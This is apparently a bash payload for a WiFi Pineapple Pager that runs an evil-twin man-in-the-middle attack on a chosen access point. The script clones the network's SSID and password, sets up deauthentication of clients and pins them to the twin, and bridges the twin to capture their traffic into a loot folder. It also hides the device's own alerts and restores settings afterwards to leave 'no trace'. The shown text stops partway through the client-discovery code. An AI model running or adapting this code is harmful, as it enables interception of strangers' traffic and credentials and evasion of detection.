#!/bin/bash
# Title: 🔥NoCapTwin All Pcaps
# Description: Evil-twin for the WiFi Pineapple Pager. Clones the target AP,
#              deauths every client onto the twin and pins them there, then
#              relays their traffic through a real uplink while capturing it all.
# Author: B3SK4R
# Version: 1.0
# Category: interception

set -uo pipefail
umask 077

PAYLOAD_NAME="eviltwin_radio1"

STATE_DIR="/tmp/eviltwin_radio1"
BACKUP_DIR="$STATE_DIR/backup"
DEAUTH_PID="$STATE_DIR/deauth.pid"
DEAUTH_BEAT="$STATE_DIR/deauth.beat"
AP_FLOOD_PID="$STATE_DIR/ap_flood.pid"
PIN_PID_FILE="$STATE_DIR/pin.pid"
CLIENT_SCAN_PID="$STATE_DIR/client_scan.pid"
TCPDUMP_PID="$STATE_DIR/tcpdump.pid"
STREAM_PID="$STATE_DIR/stream.pid"
WATCHDOG_PID="$STATE_DIR/watchdog.pid"
LOOT_DIR="/root/loot/eviltwin_radio1"

ALERT_DIR="/root/payloads/alerts"
ALERT_STASH="/root/.eviltwin_radio1_alert_stash"
STASH_ALERTS="deauth_flood_detected handshake_captured"

AP_IFACE="wlan0twin"
TWIN_RADIO="radio0"
MON_IFACE="wlan1mon"
BRIDGE="br-lan"
DEAUTH_INTERVAL=1
BRINGUP_MAX=3
MAX_WAIT=90
MAX_RUNTIME=1200
MIRROR_PORT=4444
SCRIPT_START_TS="$(date +%s)"

UPLINK_IF="wlan0cli"
UPLINK_RADIO="radio0"
NFT_TABLE="eviltwin_radio1"
DNS_PID_FILE="$STATE_DIR/dns.pid"
GATHER_PID_FILE="$STATE_DIR/gather.pid"
UPLINK_WPA_CONF="$STATE_DIR/uplink_wpa.conf"
UPLINK_SUPPLICANT_PID="$STATE_DIR/uplink_wpa.pid"
UPLINK_DHCP_PID="$STATE_DIR/uplink_dhcp.pid"
SPINNER_ID_FILE="$STATE_DIR/spinner.id"
DHCP_LEASES="/tmp/dhcp.leases"

CLEANUP_DONE=0
NAT_ACTIVE=0
FILTERS_TOUCHED=0
ALERTS_STASHED=0
HOPPING_STOPPED=0
RADIO1_TOUCHED=0
BRIDGED=0
CLI_BACKED_UP=0
UPLINK_GW=""
UPLINK_IP=""
CLI_SSID_BAK=""
CLI_KEY_BAK=""
CLI_ENC_BAK=""
CLI_BSSID_BAK=""
CLI_DIS_BAK=""
CLI_MACADDR_BAK=""
CLI_HOSTNAME_BAK=""

SELF_MACS=""

command -v LOG                  >/dev/null 2>&1 || LOG() { [[ $# -eq 2 ]] && shift; printf '%b\n' "$*"; }
command -v ERROR_DIALOG         >/dev/null 2>&1 || ERROR_DIALOG() { printf '[ERROR] %b\n' "$*" >&2; }
command -v ALERT                >/dev/null 2>&1 || ALERT() { printf '[ALERT] %b\n' "$*"; }
command -v VIBRATE              >/dev/null 2>&1 || VIBRATE() { :; }
command -v START_SPINNER        >/dev/null 2>&1 || START_SPINNER() { :; }
command -v STOP_SPINNER         >/dev/null 2>&1 || STOP_SPINNER() { :; }
command -v WAIT_FOR_INPUT       >/dev/null 2>&1 || WAIT_FOR_INPUT() { read -r -p "Enter to stop..."; }
command -v WAIT_FOR_BUTTON_PRESS >/dev/null 2>&1 || WAIT_FOR_BUTTON_PRESS() { sleep "${1:-1}"; return 1; }
command -v CONFIRMATION_DIALOG  >/dev/null 2>&1 || CONFIRMATION_DIALOG() { printf '%b\n' "$*"; return 0; }

wait_real_seconds() {
    local secs="$1" t0 elapsed
    WAIT_ABORTED=0
    t0=$(date +%s)
    if WAIT_FOR_BUTTON_PRESS "$secs"; then
        WAIT_ABORTED=1
        return 0
    fi
    elapsed=$(( $(date +%s) - t0 ))
    [[ "$elapsed" -lt "$secs" ]] && sleep $((secs - elapsed))
    return 0
}

_cleared=0
if [[ -d "$STATE_DIR" ]]; then
    for _pf in "$STATE_DIR"/*.pid; do
        [[ -s "$_pf" ]] || continue
        _q="$(cat "$_pf" 2>/dev/null)"
        [[ "$_q" =~ ^[0-9]+$ && "$_q" != "$$" ]] && { kill -9 "$_q" 2>/dev/null; _cleared=1; }
    done
fi
for _pid in $(pgrep -f 'payload-[0-9].*\.sh' 2>/dev/null); do
    [[ "$_pid" == "$$" ]] && continue
    _sf="$(tr '\0' '\n' < "/proc/$_pid/cmdline" 2>/dev/null | grep -m1 'payload-[0-9].*\.sh')"
    [[ -n "$_sf" && -f "$_sf" ]] && grep -q 'eviltwin_radio1' "$_sf" 2>/dev/null \
        && { kill -9 "$_pid" 2>/dev/null; _cleared=1; }
done
for _pid in $(pgrep -f "aireplay-ng.*$MON_IFACE" 2>/dev/null) \
            $(pgrep -f "wpa_supplicant.*$UPLINK_IF" 2>/dev/null) \
            $(pgrep -f "udhcpc.*$UPLINK_IF" 2>/dev/null); do
    [[ "$_pid" != "$$" ]] && { kill -9 "$_pid" 2>/dev/null; _cleared=1; }
done
nft delete table inet eviltwin_radio1 2>/dev/null
if [[ "$_cleared" -eq 1 ]]; then
    LOG yellow "cleared a prior run that was still going - starting fresh, no overlap"
    sleep 2
fi
rm -rf "$STATE_DIR"

art_boot() {
    LOG ""
    LOG cyan   "  +=========================+"
    LOG cyan   "  |  ##  N O  C A P  ##      |"
    LOG green  "  |  ##  T W I N  R1  ##     |"
    LOG cyan   "  +=========================+"
    LOG yellow "     radio0: on lookout"
    LOG yellow "     radio1: twin. no race."
    LOG red    "          -- B3SK4R --"
    LOG ""
}

art_twin_up() {
    LOG ""
    LOG cyan   "  +=========================+"
    LOG green  "  |   T W I N   U P   O N   |"
    LOG green  "  |       R A D I O 1        |"
    LOG cyan   "  +=========================+"
    LOG yellow "   no contention. no cap. fr."
    LOG ""
}

art_caught() {
    LOG ""
    LOG cyan   "  +=========================+"
    LOG green  "  |   G O T C H A - C A U G H T |"
    LOG cyan   "  +=========================+"
    LOG yellow "   client landed on radio1 twin"
    LOG red    "          -- B3SK4R --"
    LOG ""
}

art_cleanup() {
    LOG ""
    LOG cyan   "  +=========================+"
    LOG yellow "  | restoring : radio1   [-] |"
    LOG yellow "  | restoring : filters  [-] |"
    LOG yellow "  | restoring : recon    [-] |"
    LOG cyan   "  +=========================+"
    LOG yellow "       packing up. no trace. ghost."
    LOG ""
}

art_mitm() {
    LOG ""
    LOG cyan   "  +=========================+"
    LOG green  "  |   M I T M   I S   L I V E   |"
    LOG red    "  |   sussy baka mode: ON    |"
    LOG cyan   "  +=========================+"
    LOG yellow "   their packets ours now. fr fr"
    LOG red    "          -- B3SK4R --"
    LOG ""
}

restore_uci() {
    local option="$1" file="$2"
    if [[ -s "$file" ]]; then uci set "$option=$(cat "$file")"; else uci -q delete "$option"; fi
}

restore_alerts() {
    [[ -d "$ALERT_STASH" ]] || return 0
    local d
    for d in "$ALERT_STASH"/*; do [[ -d "$d" ]] && mv "$d" "$ALERT_DIR/" 2>/dev/null; done
    rmdir "$ALERT_STASH" 2>/dev/null
    LOG "  alerts put back - no trace"
}

stop_deauth() {
    [[ -s "$DEAUTH_PID" ]] && kill "$(cat "$DEAUTH_PID")" 2>/dev/null
    [[ -s "$AP_FLOOD_PID" ]] && kill "$(cat "$AP_FLOOD_PID")" 2>/dev/null
    [[ -s "$PIN_PID_FILE" ]] && kill "$(cat "$PIN_PID_FILE")" 2>/dev/null
    [[ -s "$CLIENT_SCAN_PID" ]] && kill "$(cat "$CLIENT_SCAN_PID")" 2>/dev/null
    for _p in $(pgrep -f "tcpdump.*wlan host" 2>/dev/null); do
        [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null
    done
    for _p in $(pgrep -f "aireplay-ng.*$MON_IFACE" 2>/dev/null); do
        [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null
    done
    rm -f "$DEAUTH_PID" "$AP_FLOOD_PID" "$CLIENT_SCAN_PID" "$PIN_PID_FILE"
}

stop_aggression() {
    [[ -s "$DEAUTH_PID" ]] && kill "$(cat "$DEAUTH_PID")" 2>/dev/null
    [[ -s "$AP_FLOOD_PID" ]] && kill "$(cat "$AP_FLOOD_PID")" 2>/dev/null
    for _p in $(pgrep -f "aireplay-ng.*$MON_IFACE" 2>/dev/null); do
        [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null
    done
    rm -f "$DEAUTH_PID" "$AP_FLOOD_PID"
}

RADIO0_BASELINE_CHANNEL="auto"
restore_radio0() {
    uci set wireless.radio0.channel="$RADIO0_BASELINE_CHANNEL"
}

disable_phy0_blockers() {
    OPEN_DIS_BAK="$(uci -q get wireless.wlan0open.disabled)"
    WPA_DIS_BAK="$(uci -q get wireless.wlan0wpa.disabled)"
    printf '%s' "${OPEN_DIS_BAK:-__ABSENT__}" > "$BACKUP_DIR/open_dis"
    printf '%s' "${WPA_DIS_BAK:-__ABSENT__}"  > "$BACKUP_DIR/wpa_dis"
    uci set wireless.wlan0open.disabled="1"
    uci set wireless.wlan0wpa.disabled="1"
}
restore_phy0_blockers() {
    local v
    if [[ -f "$BACKUP_DIR/open_dis" ]]; then
        v="$(cat "$BACKUP_DIR/open_dis")"
        if [[ "$v" == "__ABSENT__" ]]; then uci -q delete wireless.wlan0open.disabled
        else uci set wireless.wlan0open.disabled="$v"; fi
    fi
    if [[ -f "$BACKUP_DIR/wpa_dis" ]]; then
        v="$(cat "$BACKUP_DIR/wpa_dis")"
        if [[ "$v" == "__ABSENT__" ]]; then uci -q delete wireless.wlan0wpa.disabled
        else uci set wireless.wlan0wpa.disabled="$v"; fi
    fi
}

cleanup() {
    [[ "$CLEANUP_DONE" -eq 1 ]] && return
    CLEANUP_DONE=1
    LOG yellow "=== CLEANUP - packing up ==="
    art_cleanup

    stop_deauth
    for pf in "$TCPDUMP_PID" "$STREAM_PID" "$WATCHDOG_PID" "$DNS_PID_FILE" "$GATHER_PID_FILE" "$STATE_DIR/filter_guard.pid" "$STATE_DIR/channel_tracker.pid" "$CLIENT_SCAN_PID" "$UPLINK_SUPPLICANT_PID" "$UPLINK_DHCP_PID"; do
        [[ -s "$pf" ]] && kill "$(cat "$pf")" 2>/dev/null
    done
    for _p in $(pgrep -f "wpa_supplicant.*$UPLINK_IF" 2>/dev/null); do [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null; done
    for _p in $(pgrep -f "udhcpc.*$UPLINK_IF" 2>/dev/null); do [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null; done
    ip addr flush dev "$UPLINK_IF" 2>/dev/null
    [[ -s "$SPINNER_ID_FILE" ]] && STOP_SPINNER "$(cat "$SPINNER_ID_FILE")" 2>/dev/null
    if [[ -s "$SELF_HEAL_PID_FILE" ]]; then
        sh_pid="$(cat "$SELF_HEAL_PID_FILE")"
        [[ "$sh_pid" != "$$" ]] && kill "$sh_pid" 2>/dev/null
    fi
    killall tcpdump 2>/dev/null
    sleep 1

    nft delete table inet "$NFT_TABLE" 2>/dev/null
    ip route del default dev "$UPLINK_IF" metric 20 2>/dev/null
    [[ -s "$BACKUP_DIR/ip_forward" ]] && \
        sysctl -w "net.ipv4.ip_forward=$(cat "$BACKUP_DIR/ip_forward")" >/dev/null 2>&1

    if [[ -f "$BACKUP_DIR/cli_dis" ]]; then
        restore_uci "wireless.$UPLINK_IF.ssid"     "$BACKUP_DIR/cli_ssid"
        restore_uci "wireless.$UPLINK_IF.key"      "$BACKUP_DIR/cli_key"
        restore_uci "wireless.$UPLINK_IF.encryption" "$BACKUP_DIR/cli_enc"
        restore_uci "wireless.$UPLINK_IF.bssid"    "$BACKUP_DIR/cli_bssid"
        restore_uci "wireless.$UPLINK_IF.macaddr"  "$BACKUP_DIR/cli_macaddr"
        uci set wireless.$UPLINK_IF.disabled="$(cat "$BACKUP_DIR/cli_dis" 2>/dev/null || echo 1)"
        uci commit wireless
        restore_uci "network.cli.hostname" "$BACKUP_DIR/cli_hostname"
        uci commit network
        wifi up "$UPLINK_RADIO" 2>/dev/null
        LOG "  uplink restored, MAC/hostname un-spoofed - we were never here"
    fi

    local flt
    for flt in DEVICE NETWORK SSID MAC; do
        PINEAPPLE_${flt}_FILTER_CLEAR allow 2>/dev/null
        PINEAPPLE_${flt}_FILTER_CLEAR deny  2>/dev/null
        if [[ -s "$BACKUP_DIR/${flt}_allow" ]]; then
            while read -r mac; do
                [[ -n "$mac" ]] && PINEAPPLE_${flt}_FILTER_ADD allow "$mac" 2>/dev/null
            done < "$BACKUP_DIR/${flt}_allow"
        fi
        if [[ -s "$BACKUP_DIR/${flt}_deny" ]]; then
            while read -r mac; do
                [[ -n "$mac" ]] && PINEAPPLE_${flt}_FILTER_ADD deny "$mac" 2>/dev/null
            done < "$BACKUP_DIR/${flt}_deny"
        fi
        if [[ -s "$BACKUP_DIR/${flt}_mode" ]]; then
            PINEAPPLE_${flt}_FILTER_MODE "$(cat "$BACKUP_DIR/${flt}_mode")" 2>/dev/null
        fi
    done
    LOG "  filters put back how we found em"

    ip link set dev "$AP_IFACE" nomaster 2>/dev/null
    ip link set dev "$AP_IFACE" down 2>/dev/null

    uci -q delete wireless.wlan0twin
    restore_radio0
    restore_phy0_blockers
    uci commit wireless
    wifi reload
    LOG "  radio0 + wlan0open/wlan0wpa restored to factory vibes"

    restore_alerts

    PINEAPPLE_EXAMINE_RESET 2>/dev/null
    PINEAPPLE_HOPPING_START 2>/dev/null
    LOG "  recon hopping back on"

    rm -rf "$STATE_DIR"
    LOG green "cleanup done - squeaky clean, no crumbs"
}
trap cleanup EXIT INT TERM
SELF_HEAL_PID_FILE="$STATE_DIR/self_heal.pid"
MAIN_PID=$$

if [[ -d "$ALERT_STASH" ]]; then
    LOG yellow "found orphaned alerts from a past run - adopting them"
    restore_alerts
fi

build_self_macs() {
    local base m b0 v
    base="$(iw dev 2>/dev/null | awk '/addr/ {print tolower($2)}' \
        | grep -E '^([0-9a-f]{2}:){5}[0-9a-f]{2}$' | sort -u)"
    SELF_MACS=""
    for m in $base; do
        b0=$((0x${m:0:2}))
        for bit in 0 2 4 6; do
            v=$(( (b0 & 0xF8) | bit ))
            SELF_MACS="$SELF_MACS
$(printf '%02x%s' "$v" "${m:2}")"
        done
    done
    SELF_MACS="$(echo "$SELF_MACS" | grep -E '^([0-9a-f]{2}:){5}' | sort -u)"
}
is_self_mac() { echo "$SELF_MACS" | grep -qxF "${1,,}"; }
build_self_macs

REQUIRED_CMDS="PINEAPPLE_DEAUTH_CLIENT PINEAPPLE_EXAMINE_BSSID PINEAPPLE_HOPPING_STOP TEXT_PICKER PAYLOAD_GET_CONFIG PAYLOAD_SET_CONFIG aireplay-ng"
MISSING_CMDS=""
for _c in $REQUIRED_CMDS; do
    command -v "$_c" >/dev/null 2>&1 || MISSING_CMDS="${MISSING_CMDS}- $_c
"
done
if [[ -n "$MISSING_CMDS" ]]; then
    ERROR_DIALOG "Missing required commands:

${MISSING_CMDS}
Firmware changed?
Cannot continue."
    exit 1
fi
if ! iw phy phy1 info >/dev/null 2>&1; then
    ERROR_DIALOG "radio1 (phy1) not found.

This payload needs the
second radio. Cannot
continue."
    exit 1
fi
SQLITE_AVAILABLE=0
command -v sqlite3 >/dev/null 2>&1 && SQLITE_AVAILABLE=1

TARGET_BSSID="${_RECON_SELECTED_AP_BSSID:-}"
TARGET_CLIENTS="${_RECON_SELECTED_AP_CLIENT_COUNT:-0}"

if [[ -z "$TARGET_BSSID" ]]; then
    ERROR_DIALOG "No AP selected.

Open Recon, select an AP,
run this from its detail
screen."
    exit 1
fi
if is_self_mac "$TARGET_BSSID"; then
    ERROR_DIALOG "That BSSID is this Pager's
own radio. Refusing."
    exit 1
fi

channel_to_num() {
    local freq="${1%.*}"
    if [[ "$freq" -ge 2412 && "$freq" -le 2472 ]]; then
        echo $(( (freq - 2407) / 5 ))
    elif [[ "$freq" -eq 2484 ]]; then
        echo 14
    else
        return 1
    fi
}

scan_target_ap() {
    local scan block freq ssid_line
    scan="$(iw dev wlan0 scan 2>/dev/null)"
    block="$(printf '%s\n' "$scan" | awk -v b="${TARGET_BSSID,,}" '
        tolower($0) ~ "^bss "b" " || tolower($0) ~ "^bss "b"\\(" { f=1; print; next }
        f && /^BSS /                                            { exit }
        f                                                        { print }
    ')"
    [[ -z "$block" ]] && return 1

    freq="$(printf '%s\n' "$block" | awk '/freq:/{print $2; exit}')"
    [[ -z "$freq" ]] && return 1
    SCANNED_CHANNEL="$(channel_to_num "$freq")" || return 1

    ssid_line="$(printf '%s\n' "$block" | grep -m1 'SSID:')"
    SCANNED_SSID="${ssid_line#*SSID: }"
    [[ -z "$SCANNED_SSID" ]] && return 1

    if printf '%s\n' "$block" | grep -A8 -i 'RSN:' | grep -qi 'SAE'; then
        SCANNED_ENC="WPA3"
    elif printf '%s\n' "$block" | grep -qi 'RSN:'; then
        SCANNED_ENC="WPA2"
    elif printf '%s\n' "$block" | grep -qi 'WPA:'; then
        SCANNED_ENC="WPA2"
    elif printf '%s\n' "$block" | grep -qi 'capability:.*Privacy'; then
        SCANNED_ENC="WEP"
    else
        SCANNED_ENC="OPEN"
    fi
    return 0
}

LOG cyan "=== RECON: gathering our own intel, we trust nobody ==="
SCAN_OK=0
for _try in 1 2 3 4 5; do
    if scan_target_ap; then
        SCAN_OK=1
        break
    fi
    LOG "  attempt $_try/5: $TARGET_BSSID left us on read - running it back"
    sleep 2
done
if [[ "$SCAN_OK" -ne 1 ]]; then
    ERROR_DIALOG "Could not find $TARGET_BSSID
in 5 live scan attempts.

Out of range, or not
currently broadcasting.
Cannot proceed on stale
cached data."
    exit 1
fi
TARGET_SSID="$SCANNED_SSID"
TARGET_CHANNEL="$SCANNED_CHANNEL"
TARGET_ENC="$SCANNED_ENC"
LOG green "  locked in: $TARGET_SSID / ch $TARGET_CHANNEL / $TARGET_ENC - verified it ourselves, no cap"

case "$TARGET_SSID" in
    *[\"\'\\\$\`]*) ERROR_DIALOG "SSID has characters this
payload can't handle safely."; exit 1 ;;
esac
SSID_BYTES="$(printf '%s' "$TARGET_SSID" | wc -c)"
if [[ "$SSID_BYTES" -gt 32 ]]; then
    ERROR_DIALOG "SSID is $SSID_BYTES bytes.

802.11 max is 32. Cannot
clone safely."
    exit 1
fi
if [[ -z "$TARGET_CHANNEL" ]] || [[ "$TARGET_CHANNEL" -gt 14 ]]; then
    ERROR_DIALOG "Channel ${TARGET_CHANNEL:-?} is 5GHz/6GHz.

This payload only hosts a
2.4GHz twin on radio1.
Not supported yet."
    exit 1
fi

LOG cyan "=== radio vibe check ==="
RADIO_NEEDED_FIX=0

if uci -q get wireless.wlan0twin >/dev/null 2>&1; then
    LOG yellow "  leftover wlan0twin from a past run - yeeting it"
    uci -q delete wireless.wlan0twin
    RADIO_NEEDED_FIX=1
fi

cur_channel="$(uci -q get wireless.radio0.channel)"
if [[ "$cur_channel" != "$RADIO0_BASELINE_CHANNEL" ]]; then
    LOG yellow "  radio0 channel stuck on $cur_channel - back to auto"
    restore_radio0
    RADIO_NEEDED_FIX=1
fi

_strays="$(pgrep -f "aireplay-ng.*$MON_IFACE" 2>/dev/null; pgrep -f "tcpdump.*$MON_IFACE" 2>/dev/null)"
if [[ -n "$_strays" ]]; then
    LOG yellow "  stray process still clutching $MON_IFACE - ending it"
    for _p in $_strays; do
        [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null
    done
    RADIO_NEEDED_FIX=1
fi

_upl_stray="$(pgrep -f "wpa_supplicant.*$UPLINK_IF" 2>/dev/null; pgrep -f "udhcpc.*$UPLINK_IF" 2>/dev/null)"
if [[ -n "$_upl_stray" ]]; then
    LOG yellow "  stale uplink process on $UPLINK_IF - ending it"
    for _p in $_upl_stray; do [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null; done
    RADIO_NEEDED_FIX=1
fi
ifdown cli 2>/dev/null
ip addr flush dev "$UPLINK_IF" 2>/dev/null
if [[ "$(uci -q get wireless.$UPLINK_IF.disabled)" != "1" ]] \
   || [[ -n "$(uci -q get wireless.$UPLINK_IF.bssid)" ]] \
   || [[ -n "$(uci -q get wireless.$UPLINK_IF.macaddr)" ]]; then
    LOG yellow "  $UPLINK_IF left pinned at a target - resetting to baseline"
    if [[ -f "$BACKUP_DIR/cli_dis" ]]; then
        restore_uci "wireless.$UPLINK_IF.ssid"       "$BACKUP_DIR/cli_ssid"
        restore_uci "wireless.$UPLINK_IF.key"        "$BACKUP_DIR/cli_key"
        restore_uci "wireless.$UPLINK_IF.encryption" "$BACKUP_DIR/cli_enc"
        restore_uci "wireless.$UPLINK_IF.bssid"      "$BACKUP_DIR/cli_bssid"
        restore_uci "wireless.$UPLINK_IF.macaddr"    "$BACKUP_DIR/cli_macaddr"
        uci set wireless.$UPLINK_IF.disabled="$(cat "$BACKUP_DIR/cli_dis" 2>/dev/null || echo 1)"
        restore_uci "network.cli.hostname" "$BACKUP_DIR/cli_hostname"
        uci commit network
    else
        uci set wireless.$UPLINK_IF.disabled="1"
        uci -q delete wireless.$UPLINK_IF.bssid
        uci -q delete wireless.$UPLINK_IF.macaddr
        uci -q delete network.cli.hostname
        uci commit network
    fi
    RADIO_NEEDED_FIX=1
fi

if [[ "$RADIO_NEEDED_FIX" -eq 1 ]]; then
    uci commit wireless
    wifi reload
    sleep 5
    LOG green "  radios back to known-good baseline - she ready"
else
    LOG green "  radios already clean af - we move"
fi

mkdir -p "$STATE_DIR" "$BACKUP_DIR" "$LOOT_DIR"
echo $$ > "$STATE_DIR/main.pid"

(
    while kill -0 "$MAIN_PID" 2>/dev/null; do
        sleep 3
    done
    if [[ -d "$STATE_DIR" ]]; then
        LOG red "main process dipped without cleaning up - I got you"
        cleanup
    fi
) &
echo $! > "$SELF_HEAL_PID_FILE"

art_boot
LOG cyan "=== NO CAP TWIN // ALL PCAPS // lets get it ==="
LOG "SSID $TARGET_SSID / ch $TARGET_CHANNEL / ${TARGET_ENC:-?}"
LOG "BSSID $TARGET_BSSID  clients $TARGET_CLIENTS"

case "${TARGET_ENC^^}" in
    *WPA2*)           TWIN_MODE="WPA2" ;;
    *WPA3*|*SAE*)     TWIN_MODE="WPA3" ;;
    *WPA*)            TWIN_MODE="WPA2" ;;
    *WEP*)            TWIN_MODE="WEP"  ;;
    *OPEN*|*NONE*|"") TWIN_MODE="OPEN" ;;
    *)                TWIN_MODE="WPA2" ;;
esac
[[ "$TWIN_MODE" == "WEP" ]] && { ERROR_DIALOG "Target is WEP. The Pager
cannot serve WEP."; exit 1; }
if [[ "$TWIN_MODE" == "WPA3" ]]; then
    CONFIRMATION_DIALOG "WPA3-only target.
Twin runs WPA2.
WPA3-only clients refuse.

Try anyway?" || exit 0
    TWIN_MODE="WPA2"
fi

PREFLIGHT="- stop recon hopping
- bring up twin on radio1 (band/channel switched for the run)
"
FIX_ALERTS=""
for a in $STASH_ALERTS; do
    [[ -d "$ALERT_DIR/$a" && -n "$(ls -A "$ALERT_DIR/$a" 2>/dev/null)" ]] && FIX_ALERTS="$FIX_ALERTS $a"
done
[[ -n "$FIX_ALERTS" ]] && PREFLIGHT="${PREFLIGHT}- disable alerts:$FIX_ALERTS
"

TARGET_PSK=""
if [[ "$TWIN_MODE" != "OPEN" ]]; then
    PSK_KEY="psk_${TARGET_BSSID//:/}"
    SAVED_PSK="$(PAYLOAD_GET_CONFIG "$PAYLOAD_NAME" "$PSK_KEY" 2>/dev/null)"
    while true; do
        TARGET_PSK="$(TEXT_PICKER "PSK for $TARGET_SSID" "${SAVED_PSK:-}")"
        [[ -z "$TARGET_PSK" ]] && { LOG "Cancelled"; exit 0; }
        [[ ${#TARGET_PSK} -ge 8 && ${#TARGET_PSK} -le 63 ]] && break
        ERROR_DIALOG "WPA2 PSK must be 8-63 chars.
You entered ${#TARGET_PSK}."
    done
    PAYLOAD_SET_CONFIG "$PAYLOAD_NAME" "$PSK_KEY" "$TARGET_PSK" 2>/dev/null
fi

CONFIRMATION_DIALOG "NO CAP TWIN

$TARGET_SSID / $TWIN_MODE ch$TARGET_CHANNEL

bouta clone it n yoink the
clients.

we doin this? fr?" || exit 0

LOG cyan "=== preflight - setting the stage ==="
cat /proc/sys/net/ipv4/ip_forward        > "$BACKUP_DIR/ip_forward"

if [[ -n "$FIX_ALERTS" ]]; then
    mkdir -p "$ALERT_STASH"
    for a in $FIX_ALERTS; do mv "$ALERT_DIR/$a" "$ALERT_STASH/" 2>/dev/null; done
    ALERTS_STASHED=1
    LOG "  alerts stashed so they dont snitch"
fi

PINEAPPLE_HOPPING_STOP 2>/dev/null
PINEAPPLE_EXAMINE_BSSID "$TARGET_BSSID" 2>/dev/null
HOPPING_STOPPED=1
LOG "  recon locked onto $TARGET_BSSID (ch $TARGET_CHANNEL) - eyes on target"

for FLT in DEVICE NETWORK SSID MAC; do
    eval "PINEAPPLE_${FLT}_FILTER_MODE" 2>/dev/null | grep -qi 'deny' \
        && echo deny > "$BACKUP_DIR/${FLT}_mode" || echo allow > "$BACKUP_DIR/${FLT}_mode"
    eval "PINEAPPLE_${FLT}_FILTER_LIST allow" 2>/dev/null \
        | grep -vi 'no .* in .* filter' > "$BACKUP_DIR/${FLT}_allow"
    eval "PINEAPPLE_${FLT}_FILTER_LIST deny" 2>/dev/null \
        | grep -vi 'no .* in .* filter' > "$BACKUP_DIR/${FLT}_deny"
    if [[ -s "$BACKUP_DIR/${FLT}_allow" ]]; then
        echo allow > "$BACKUP_DIR/${FLT}_mode"
    fi
done
FILTERS_TOUCHED=1

for FLT in DEVICE NETWORK SSID MAC; do
    PINEAPPLE_${FLT}_FILTER_CLEAR deny 2>/dev/null
    PINEAPPLE_${FLT}_FILTER_MODE deny 2>/dev/null
done
LOG "  filters: deny mode + empty list = everybody is invited"

(
    sleep "$MAX_RUNTIME"
    LOG red "watchdog says time is up"
    cleanup
) &
echo $! > "$WATCHDOG_PID"

LOG cyan "=== spinning up the twin on radio0 ==="
RADIO1_TOUCHED=1

twin_hostapd_up() {
    hostapd_cli -i "$AP_IFACE" status 2>/dev/null | grep -q '^state=ENABLED'
}
twin_is_up_r1() {
    twin_hostapd_up || return 1
    [[ "$(uci -q get wireless.$AP_IFACE.ssid)" == "$TARGET_SSID" ]] || return 1
    if [[ "$TWIN_MODE" != "OPEN" ]]; then
        [[ "$(uci -q get wireless.$AP_IFACE.key)" == "$TARGET_PSK" ]] || return 1
    fi
    return 0
}
client_on_twin() {
    logread | tail -80 | grep -qE "$AP_IFACE: (AP-STA-CONNECTED|EAPOL-4WAY-HS-COMPLETED)"
}

BRINGUP_TRIES=0
TWIN_UP=0
ABORTED=0
while [[ "$BRINGUP_TRIES" -lt "$BRINGUP_MAX" ]]; do
    BRINGUP_TRIES=$((BRINGUP_TRIES + 1))

    disable_phy0_blockers

    uci set wireless.radio0.channel="$TARGET_CHANNEL"

    uci set wireless.wlan0twin=wifi-iface
    uci set wireless.wlan0twin.device="radio0"
    uci set wireless.wlan0twin.ifname="$AP_IFACE"
    uci set wireless.wlan0twin.mode="ap"
    uci set wireless.wlan0twin.hidden="0"
    uci set wireless.wlan0twin.ssid="$TARGET_SSID"
    uci set wireless.wlan0twin.network="lan"
    if [[ "$TWIN_MODE" == "OPEN" ]]; then
        uci set wireless.wlan0twin.encryption="none"
    else
        uci set wireless.wlan0twin.encryption="psk2"
        uci set wireless.wlan0twin.key="$TARGET_PSK"
    fi
    uci set wireless.wlan0twin.disabled="0"
    uci commit wireless

    wifi reload

    S=0
    while [[ "$S" -lt 12 ]]; do
        wait_real_seconds 1; [[ "$WAIT_ABORTED" -eq 1 ]] && { ABORTED=1; break; }
        S=$((S + 1))
        twin_hostapd_up && break
    done
    [[ "$ABORTED" -eq 1 ]] && break

    sleep 1
    if twin_is_up_r1 || client_on_twin; then
        TWIN_UP=1
        LOG green "  twin up on attempt $BRINGUP_TRIES - phy0 is ours"
        break
    fi
    LOG yellow "  attempt $BRINGUP_TRIES: wlan0twin didnt verify - running it back"
done

if [[ "$ABORTED" -eq 1 ]]; then
    LOG yellow "you hit the button mid-bringup - aight, bailing"
    exit 0
fi
if [[ "$TWIN_UP" -ne 1 ]]; then
    ERROR_DIALOG "Twin didn't come up on
radio0 after $BRINGUP_MAX tries.

Check wlan0open/wlan0wpa
got disabled and phy0 is
free to host the twin."
    exit 1
fi

for FLT in DEVICE NETWORK SSID MAC; do
    PINEAPPLE_${FLT}_FILTER_CLEAR deny 2>/dev/null
    PINEAPPLE_${FLT}_FILTER_MODE deny 2>/dev/null
done

ip link set dev "$AP_IFACE" up 2>/dev/null
if ip link set dev "$AP_IFACE" master "$BRIDGE" 2>/dev/null; then
    BRIDGED=1
    LOG "  $AP_IFACE bridged onto $BRIDGE - pipes connected"
else
    LOG red "  couldnt bridge $AP_IFACE onto $BRIDGE - clients join but get no LAN/capture, thats cooked"
fi

ELAPSED=$(( $(date +%s) - SCRIPT_START_TS ))
art_twin_up
LOG green "  twin is UP on $AP_IFACE ch $TARGET_CHANNEL (${ELAPSED}s) - serving looks"

LOG cyan "=== opening fire on the real AP ==="
rm -f "$DEAUTH_BEAT"

CHANNEL_FILE="$STATE_DIR/live_channel"
echo "$TARGET_CHANNEL" > "$CHANNEL_FILE"

discover_clients() {
    local raw macs m out="" secs="${1:-$CLIENT_SCAN_SECS}"
    raw="$(timeout "$secs" tcpdump -i "$MON_IFACE" -n -e \
        "wlan host $TARGET_BSSID" 2>/dev/null)"
    macs="$(printf '%s\n' "$raw" | sed -E 's/(DA|SA|RA|TA|BSSID):/ /g' \
        | grep -oE '([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}' \
        | tr 'A-F' 'a-f' | sort -u)"
    for m in $macs; do
        [[ "$m" == "${TARGET_BSSID,,}" ]] && continue
        [[ "$m" == "ff:ff:ff:ff:ff:ff" ]] && continue
        case "$m" in 01:00:5e:*|33:33:*|01:80:c2:*|00:00:00:00:00:00) continue ;; esac
        is_self_mac "$m" && continue
        out="${out}${m}
"
    done
    printf '%s' "$out"
}

